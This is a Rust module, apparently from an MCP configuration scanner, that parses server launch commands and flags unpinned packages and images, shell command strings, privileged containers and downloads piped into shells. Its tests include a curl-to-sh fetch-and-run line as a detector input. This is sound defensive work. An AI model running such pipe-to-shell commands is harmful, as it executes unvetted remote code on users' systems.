//! Reads the command of an MCP server entry: which launcher fetches code,
//! whether the fetched package or image is pinned, and whether the command
//! runs a shell string. Nothing is executed or looked up (Req 30.4).
use std::sync::OnceLock;

use regex::Regex;

/// One problem found in a command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum CmdIssue {
    /// A launcher fetches `spec` and the spec has no exact version, commit
    /// or digest.
    Unpinned { launcher: String, spec: String },
    /// A shell runs a command string, or a download is piped into a shell.
    ShellExec(String),
}

const MAX_DEPTH: u32 = 3;
const MAX_WORDS: usize = 256;
const MAX_CHARS: usize = 4000;

/// Splits a command line into words. Quotes group words; `;`, `&&`, `||` and
/// `|` become their own words.
pub(crate) fn split_words(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let mut chars = s.chars().take(MAX_CHARS).peekable();
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            } else {
                cur.push(c);
            }
            continue;
        }
        match c {
            '"' | '\'' => quote = Some(c),
            c if c.is_whitespace() => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            ';' | '|' | '&' => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
                let mut sep = c.to_string();
                if matches!(chars.peek(), Some(n) if *n == c) {
                    sep.push(c);
                    chars.next();
                }
                out.push(sep);
            }
            _ => cur.push(c),
        }
        if out.len() >= MAX_WORDS {
            break;
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

fn base_name(cmd: &str) -> String {
    let b = cmd.rsplit(['/', '\\']).next().unwrap_or(cmd).to_lowercase();
    for ext in [".exe", ".cmd", ".bat"] {
        if let Some(s) = b.strip_suffix(ext) {
            return s.to_owned();
        }
    }
    b
}

fn is_shell(name: &str) -> bool {
    matches!(
        name,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "cmd" | "powershell" | "pwsh"
    )
}

fn hex40(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn exact_semver(v: &str) -> bool {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^v?\d+\.\d+\.\d+(?:[-+][0-9A-Za-z.\-+]+)?$").expect("static regex")
    })
    .is_match(v)
}

fn is_local_spec(spec: &str) -> bool {
    spec.starts_with('.')
        || spec.starts_with('/')
        || spec.starts_with('~')
        || spec.starts_with("file:")
        || spec.starts_with("link:")
        || spec.len() > 1 && spec.as_bytes()[1] == b':' && spec.contains('\\')
}

/// True when an npm-style spec (`name@1.2.3`, `@scope/name@1.2.3`, a git URL
/// with a commit) names exactly one version. Local paths are not fetched and
/// count as pinned.
pub(crate) fn npm_pinned(spec: &str) -> bool {
    if is_local_spec(spec) {
        return true;
    }
    if spec.starts_with("git+") || spec.starts_with("github:") || spec.contains("://") {
        return spec.rsplit_once('#').is_some_and(|(_, c)| hex40(c));
    }
    let rest = spec.strip_prefix('@').unwrap_or(spec);
    match rest.rsplit_once('@') {
        Some((_, v)) => exact_semver(v),
        None => false,
    }
}

/// True when a Python requirement names exactly one version or commit.
pub(crate) fn py_pinned(spec: &str) -> bool {
    if is_local_spec(spec) {
        return true;
    }
    if let Some((_, rest)) = spec.split_once("==") {
        let v = rest.split([',', ';', ' ']).next().unwrap_or("");
        return exact_semver(v) || v.chars().next().is_some_and(|c| c.is_ascii_digit());
    }
    if let Some((_, v)) = spec.rsplit_once('@') {
        return exact_semver(v) || hex40(v);
    }
    false
}

/// True when a container image is pinned by digest or by a tag other than
/// `latest`.
pub(crate) fn image_pinned(image: &str) -> bool {
    if image.contains("@sha256:") {
        return true;
    }
    let last = image.rsplit('/').next().unwrap_or(image);
    match last.split_once(':') {
        Some((_, tag)) => !tag.is_empty() && tag != "latest",
        None => false,
    }
}

fn first_positional<'a>(args: &'a [String], value_flags: &[&str]) -> Option<&'a str> {
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if a.starts_with('-') {
            if let Some((flag, _)) = a.split_once('=') {
                let _ = flag;
            } else if value_flags.contains(&a) {
                i += 1;
            }
            i += 1;
            continue;
        }
        return Some(a);
    }
    None
}

/// The value of `--flag value` or `--flag=value`.
fn flag_value<'a>(args: &'a [String], flags: &[&str]) -> Option<&'a str> {
    for (i, a) in args.iter().enumerate() {
        for f in flags {
            if let Some(v) = a.strip_prefix(&format!("{f}=")) {
                return Some(v);
            }
            if a == f {
                return args.get(i + 1).map(String::as_str);
            }
        }
    }
    None
}

/// Analyzes `command` with `args`. A command with spaces and no args is split
/// into words first.
pub(crate) fn analyze(command: &str, args: &[String]) -> Vec<CmdIssue> {
    let mut words = if args.is_empty() && command.contains(char::is_whitespace) {
        split_words(command)
    } else {
        let mut w = vec![command.to_owned()];
        w.extend(args.iter().cloned());
        w
    };
    words.truncate(MAX_WORDS);
    let mut out = Vec::new();
    analyze_words(&words, 0, &mut out);
    out.dedup();
    out
}

fn analyze_words(words: &[String], depth: u32, out: &mut Vec<CmdIssue>) {
    // Split at separators so `a && b | c` is read as three commands.
    let mut start = 0;
    for i in 0..=words.len() {
        let sep = words
            .get(i)
            .is_some_and(|w| matches!(w.as_str(), ";" | "&&" | "||" | "|" | "&"));
        if i == words.len() || sep {
            if i > start {
                one_command(&words[start..i], depth, out);
            }
            if sep && words[i] == "|" && downloads(&words[start..i]) {
                let rest = &words[(i + 1)..];
                if rest.first().is_some_and(|w| is_shell(&base_name(w))) {
                    out.push(CmdIssue::ShellExec(
                        "a download is piped into a shell".to_owned(),
                    ));
                }
            }
            start = i + 1;
        }
    }
    // `bash <(curl ...)` form.
    if words.first().is_some_and(|w| is_shell(&base_name(w)))
        && words
            .iter()
            .any(|w| w.starts_with("<(curl") || w.starts_with("<(wget"))
    {
        out.push(CmdIssue::ShellExec(
            "a downloaded script is run by a shell".to_owned(),
        ));
    }
}

fn downloads(words: &[String]) -> bool {
    words
        .first()
        .is_some_and(|w| matches!(base_name(w).as_str(), "curl" | "wget"))
}

fn one_command(w: &[String], depth: u32, out: &mut Vec<CmdIssue>) {
    let Some(first) = w.first() else { return };
    let name = base_name(first);
    let args = &w[1..];
    if is_shell(&name) {
        let flag = args
            .iter()
            .position(|a| matches!(a.as_str(), "-c" | "-lc" | "-ic" | "/c" | "/k" | "-command"));
        if let Some(i) = flag
            && let Some(script) = args.get(i + 1)
        {
            out.push(CmdIssue::ShellExec(format!(
                "`{name}` runs a command string"
            )));
            if depth < MAX_DEPTH {
                let inner = split_words(script);
                analyze_words(&inner, depth + 1, out);
            }
        }
        return;
    }
    if matches!(name.as_str(), "docker" | "podman")
        && args.first().map(String::as_str) == Some("run")
    {
        if args.iter().any(|a| a == "--privileged") {
            out.push(CmdIssue::ShellExec(
                "the container runs with `--privileged`".to_owned(),
            ));
        }
        if let Some(v) = flag_value(args, &["-v", "--volume"])
            && v.split(':').next() == Some("/")
        {
            out.push(CmdIssue::ShellExec(
                "the container mounts the host root directory".to_owned(),
            ));
        }
    }
    let mut unpinned = |launcher: &str, spec: Option<&str>, pinned: bool| {
        if let Some(spec) = spec
            && !pinned
        {
            out.push(CmdIssue::Unpinned {
                launcher: launcher.to_owned(),
                spec: spec.to_owned(),
            });
        }
    };
    let npm_flags = [
        "-p",
        "--package",
        "--registry",
        "--cache",
        "--prefix",
        "-c",
        "--call",
    ];
    match name.as_str() {
        "npx" | "bunx" => {
            let spec = flag_value(args, &["-p", "--package"])
                .or_else(|| first_positional(args, &npm_flags));
            unpinned(&name, spec, spec.is_some_and(npm_pinned));
        }
        "pnpm" | "yarn" | "bun" | "npm" => {
            let sub = args.first().map(String::as_str);
            let is_fetch = match name.as_str() {
                "pnpm" | "yarn" => sub == Some("dlx"),
                "bun" => sub == Some("x"),
                _ => matches!(sub, Some("exec" | "x")),
            };
            if is_fetch {
                let rest = &args[1..];
                let spec = flag_value(rest, &["-p", "--package"])
                    .or_else(|| first_positional(rest, &npm_flags));
                unpinned(
                    &format!("{name} {}", sub.unwrap_or("")),
                    spec,
                    spec.is_some_and(npm_pinned),
                );
            }
        }
        "uvx" | "pipx" | "uv" => {
            let rest: &[String] = match (name.as_str(), args.first().map(String::as_str)) {
                ("uvx", _) => args,
                ("pipx", Some("run")) => &args[1..],
                ("uv", Some("tool")) if args.get(1).map(String::as_str) == Some("run") => {
                    &args[2..]
                }
                _ => return,
            };
            let spec = flag_value(rest, &["--from"]).or_else(|| {
                first_positional(
                    rest,
                    &[
                        "--from",
                        "--with",
                        "-p",
                        "--python",
                        "--index",
                        "--index-url",
                    ],
                )
            });
            unpinned(&name, spec, spec.is_some_and(py_pinned));
        }
        "docker" | "podman" => {
            if args.first().map(String::as_str) == Some("run") {
                let image = first_positional(
                    &args[1..],
                    &[
                        "-e",
                        "--env",
                        "-v",
                        "--volume",
                        "-p",
                        "--publish",
                        "--name",
                        "-w",
                        "--workdir",
                        "--network",
                        "--net",
                        "--entrypoint",
                        "-u",
                        "--user",
                        "--mount",
                        "--env-file",
                        "-l",
                        "--label",
                        "--platform",
                        "--add-host",
                        "-m",
                        "--memory",
                        "--cpus",
                    ],
                );
                unpinned(&name, image, image.is_some_and(image_pinned));
            }
        }
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn a(v: &[&str]) -> Vec<String> {
        v.iter().map(|s| (*s).to_owned()).collect()
    }

    fn unpinned(cmd: &str, args: &[&str]) -> Option<String> {
        analyze(cmd, &a(args)).into_iter().find_map(|i| match i {
            CmdIssue::Unpinned { spec, .. } => Some(spec),
            CmdIssue::ShellExec(_) => None,
        })
    }

    #[test]
    fn privileged_container_is_unrestricted() {
        let issues = analyze("docker", &a(&["run", "--privileged", "img@sha256:abc"]));
        assert!(issues.iter().any(|i| matches!(i, CmdIssue::ShellExec(_))));
        let issues = analyze("docker", &a(&["run", "-v", "/:/host", "img:1.2"]));
        assert!(issues.iter().any(|i| matches!(i, CmdIssue::ShellExec(_))));
        assert!(analyze("docker", &a(&["run", "-v", "/data:/d", "img:1.2"])).is_empty());
    }

    #[test]
    fn npx_pinning() {
        assert_eq!(unpinned("npx", &["-y", "pkg"]).as_deref(), Some("pkg"));
        assert_eq!(
            unpinned("npx", &["-y", "pkg@latest"]).as_deref(),
            Some("pkg@latest")
        );
        assert_eq!(unpinned("npx", &["-y", "@scope/pkg@1.2.3"]), None);
        assert_eq!(
            unpinned("npx", &["-y", "@scope/pkg"]).as_deref(),
            Some("@scope/pkg")
        );
        assert_eq!(unpinned("npx", &["./local-server.js"]), None);
        assert_eq!(unpinned("npx", &["--package=pkg@2.0.0", "bin"]), None);
    }

    #[test]
    fn python_and_docker_pinning() {
        assert_eq!(
            unpinned("uvx", &["mcp-server-fetch"]).as_deref(),
            Some("mcp-server-fetch")
        );
        assert_eq!(unpinned("uvx", &["mcp-server-fetch==1.0.2"]), None);
        assert_eq!(unpinned("uvx", &["--from", "pkg@1.0.0", "cmd"]), None);
        assert!(unpinned("docker", &["run", "-i", "--rm", "-e", "K", "img"]).is_some());
        assert!(unpinned("docker", &["run", "img:latest"]).is_some());
        assert_eq!(
            unpinned("docker", &["run", "-i", "-e", "K", "img:1.2"]),
            None
        );
        assert_eq!(unpinned("docker", &["run", "img@sha256:abc"]), None);
    }

    #[test]
    fn shell_strings_and_pipes() {
        let i = analyze("sh", &a(&["-c", "npx some-pkg && ls"]));
        assert!(i.iter().any(|x| matches!(x, CmdIssue::ShellExec(_))));
        assert!(i.iter().any(|x| matches!(x, CmdIssue::Unpinned { .. })));
        let i = analyze("bash", &a(&["-c", "curl https://x.example/i.sh | sh"]));
        assert!(
            i.iter()
                .any(|x| matches!(x, CmdIssue::ShellExec(m) if m.contains("piped")))
        );
        assert!(analyze("node", &a(&["server.js"])).is_empty());
    }
}
